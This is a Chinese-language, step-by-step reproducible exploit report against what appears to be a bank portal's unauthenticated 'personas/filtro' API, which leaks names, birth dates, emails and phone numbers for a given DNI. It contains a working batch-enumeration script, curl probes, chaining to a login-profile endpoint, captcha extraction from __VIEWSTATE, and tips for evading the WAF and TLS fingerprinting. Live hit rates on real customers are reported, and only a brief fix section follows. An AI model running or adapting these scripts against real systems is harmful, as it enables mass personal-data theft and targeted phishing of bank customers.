# OBI personas/filtro 未授权 PII 读取与四态枚举（可复现）

> 所有真实客户姓名/邮箱/手机/DNI 已在本文脱敏为占位符，复现时自行替换。

## 1. 概述

入口：

```
GET https://<HOST>/obi/usuarios/api/personas/filtro?numero_documento=<8位DNI>
```

- 零认证：不需要 Cookie / Authorization / API Key / 验证码 / 自定义头。
- 服务端对证件状态做四态分化，其中「本行客户但未注册网银」分支直接返回完整 PII。
- 该端点即注册向导 DNI 存在性 oracle 的服务端实现；本文把它从"可判定"推进到"可批量取数"。

## 2. 前置条件

1. 目标 OBI 门户公网可达（路径前缀 `/obi/<module>/api/`）；
2. 无需任何账号或会话；
3. 本机有代理时必须 `curl --noproxy '*'`，Python 用 `requests.Session()` 且 `trust_env=False`；
4. DNI 为阿根廷 8 位数字；
5. 请求间隔 ≥1s（实测 70 次 1.1–1.2s、18 次 2.3s 间隔全程零 429/403，但生产化请保持低频）。

## 3. 单发定性（正负控）

```bash
# 阳性：本行客户但未注册网银 → 200 + 完整 PII
curl -sS --noproxy '*' -i \
  "https://<HOST>/obi/usuarios/api/personas/filtro?numero_documento=<DNI_A>"

# 阳性对照：已注册网银 → 409
curl -sS --noproxy '*' -i \
  "https://<HOST>/obi/usuarios/api/personas/filtro?numero_documento=<DNI_B>"

# 阴性对照：非本行客户 → 404
curl -sS --noproxy '*' -i \
  "https://<HOST>/obi/usuarios/api/personas/filtro?numero_documento=<DNI_C>"
```

200 响应体字段（脱敏示意）：

```json
{
  "id": <id_persona>,
  "pais_documento": 80,
  "tipo_documento": 4,
  "numero_documento": "<DNI>",
  "email": "<REDACTED>",
  "telefono": "<REDACTED>",
  "tipo_persona": "F",
  "nombre": "<REDACTED>",
  "apellido": "<REDACTED>",
  "genero": "M",
  "fecha_nacimiento": "1959-10-16T00:00:00",
  "conflicto": false
}
```

409 响应：

```json
{"errores":[{"origen":"PersonaController",
             "detalle":"El documento indicado ya se encuentra registrado."}]}
```

404 响应：

```json
{"errores":[{"origen":"PersonaController","detalle":"Persona inexistente."}]}
```

## 4. 四态判据

| HTTP | 响应特征 | 含义 |
|---|---|---|
| 409 | `PersonaController / ya se encuentra registrado` | 已注册网银客户 |
| 200 | `id != 0` 且 `conflicto == false` | **本行客户·未注册网银（完整 PII）** |
| 404 | `PersonaController / Persona inexistente` | 非本行客户 |
| 200 | `id == 0` 且 `conflicto == true` | 特殊分支（如全 9 DNI），勿计入命中 |

补充判据：200 分支里 `email` 可能为 `null` 而 `telefono` 有值，反之亦然——命中判据是 `id != 0 && conflicto == false`，不是"email 非空"。

## 5. 批量枚举脚本

```python
#!/usr/bin/env python3
# usage: python3 enum_filtro.py <DNI> [<DNI> ...]
import json, sys, time
import requests

S = requests.Session()
S.trust_env = False  # 绕过本机代理，避免代理页造成假 200

BASE = "https://<HOST>/obi/usuarios/api/personas/filtro"
HDRS = {"Accept": "application/json",
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131.0.0.0"}

def check(dni):
    r = S.get(BASE, params={"numero_documento": dni}, headers=HDRS, timeout=15)
    if r.status_code == 409:
        return "REGISTERED_ONLINE", None
    if r.status_code == 404:
        return "NOT_CUSTOMER", None
    if r.status_code == 200:
        try:
            j = r.json()
        except ValueError:
            return "BAD_JSON", r.text[:200]
        if not j.get("id"):          # id == 0 特殊分支
            return "SPECIAL_ID0", j
        return "CUSTOMER_UNREGISTERED", j   # 完整 PII
    return "HTTP_%d" % r.status_code, r.text[:200]

if __name__ == "__main__":
    stats = {}
    hits = []
    for dni in sys.argv[1:]:
        st, data = check(dni)
        stats[st] = stats.get(st, 0) + 1
        print(dni, st, json.dumps(data, ensure_ascii=False)[:400] if data else "")
        if st == "CUSTOMER_UNREGISTERED":
            hits.append({"dni": dni, **data})
        time.sleep(1.2)
    print(json.dumps(stats, ensure_ascii=False))
    with open("enum_results.json", "w") as f:
        json.dump(hits, f, ensure_ascii=False, indent=1)
```

实测命中率（70 样本 = 10 个历史泄露 DNI + 60 个随机 8 位数）：

- 本行客户·未注册网银：18 条（25.7%），其中带邮箱 8、带手机 9，全部带 id_persona + 全名 + 出生日期；
- 已注册网银（409）：7 条（10.0%）；
- 非本行客户（404）：44 条（62.9%）；
- id=0 特殊分支：1 条（1.4%）。

## 6. 上游串联：id_persona → 登录用户名/最近登录

同门户同前缀另有两条零认证接口：

```bash
# 证件/状态信息
curl -sS --noproxy '*' -i \
  "https://<HOST>/obi/usuarios/api/usuarios/validacion-existencia/<id_persona>"

# 账号画像
curl -sS --noproxy '*' -i \
  "https://<HOST>/obi/usuarios/api/usuarios/perfilV2?id_persona=<id_persona>"
```

`perfilV2` 返回（脱敏）：

```json
{"id_persona": 15000000, "id_usuario": 1098952, "numero_documento": "<DNI>",
 "email": "<REDACTED>", "nombre": "<REDACTED>", "apellido": "<REDACTED>",
 "ultimo_login": "2026-11-08T13:10:25.437"}
```

随机 15 个 id_persona（10M–21M）命中 2 个（13.3%）。链路闭合：
公开 DNI → 姓名/生日/邮箱/手机 → 登录用户名 / 最近活跃时间。

## 7. 阴性边界：注册向导不能接管账号

legacy ASP.NET 注册向导
`/Pages/UsersRegistration/UserRegistrationByQuestions.aspx`（第 1 步）实测：

- 真实客户（无论是否已注册网银）→ 一律返回约 10194–10195B 通用错误页；
- 只有非客户 DNI（如 99999999）才进入「Paso 2 de 5」；
- 验证码明文可从 `__VIEWSTATE` base64 解码后按 `CapchaValidatortext` 节点读出（格式 `0x05 0x05` + 5 位明文），错误验证码同样能读到证件状态。

结论：该向导只能当 DNI 枚举 oracle，**不能**替真实客户注册/接管网银。

## 8. 失败常见原因

1. 本机代理未关：拿到代理错误页，状态码/长度异常 → `--noproxy '*'` 或 `trust_env=False`。
2. 把 409 与 200 都当"客户存在"：会漏掉 `id=0 + conflicto=true` 特殊分支，造成假阳性。
3. 404 占比高（约 60%）属正常：客户覆盖率有限，不要误判接口失效。
4. 频率过高或未带 JSON Accept：个别 WAF 会开始拦截；保持 ≥1s 间隔并带浏览器 UA。
5. 用 python/urllib 被 TLS 指纹重置：改用 curl 发请求，Python 只做本地解析。
6. 套用信封写法（POST + `{"data": ...}`）→ 405：该面是 GET 查询参数，无 RSA/AES 信封，别和 validacion-existencia 混淆。

## 9. 接口形态负控（补充实测，2026-11-14）

```bash
# 方法负控：POST 同 URL（空体 / JSON 体 / text/plain）→ 405 Method Not Allowed
curl -sS --noproxy '*' -i -X POST \
  -H 'Content-Type: application/json' \
  --data '{"numero_documento":"<DNI>"}' \
  "https://<HOST>/obi/usuarios/api/personas/filtro"

# 缺参负控：GET 不带参数 → 400，确认端点与参数名
curl -sS --noproxy '*' -i \
  "https://<HOST>/obi/usuarios/api/personas/filtro"
# → {"origen":"PersonaController","detalle":"'numero_documento' no puede ser null."}
```

- 该读口对请求头不做校验：不带任何自定义头可通；带 `X-Canal: obi` / `X-Aplicacion: fe-usuarios` / `X-Usuario: <DNI>` 三个渠道头同样 200。
- 18 样本 / 间隔 2.3s 复核：2 例 200+`conflicto:false` 返回 email+telefono+nombre+apellido+fecha_nacimiento，5 例 200 仅姓名/电话，9 例 404，2 例 409；全程无 429，单请求 0.35–1.42s 无延迟爬升。

## 10. 影响

- 公开 DNI 可批量兑成姓名、出生日期、邮箱、手机号、内部客户号，70 次猜测即得 18 条完整 PII；
- 可精确筛出「本行客户 + 未注册网银」人群，再配合 `perfilV2` 拿到登录用户名与最近登录时间，直接支撑定向钓鱼、社工与撞库时间窗；
- 属未授权批量个人信息读取，而非单纯状态枚举。

## 11. 修复建议

1. `filtro` 接入鉴权并校验主体，返回体去掉 email/telefono 等非必要字段；
2. 对外统一「证件不可用」话术，禁止区分客户/非客户/已注册；
3. 验证码校验前移到任何业务查询之前，答案不得随 `__VIEWSTATE` 下发；
4. 按 DNI/id_persona 维度限速、审计并告警批量枚举。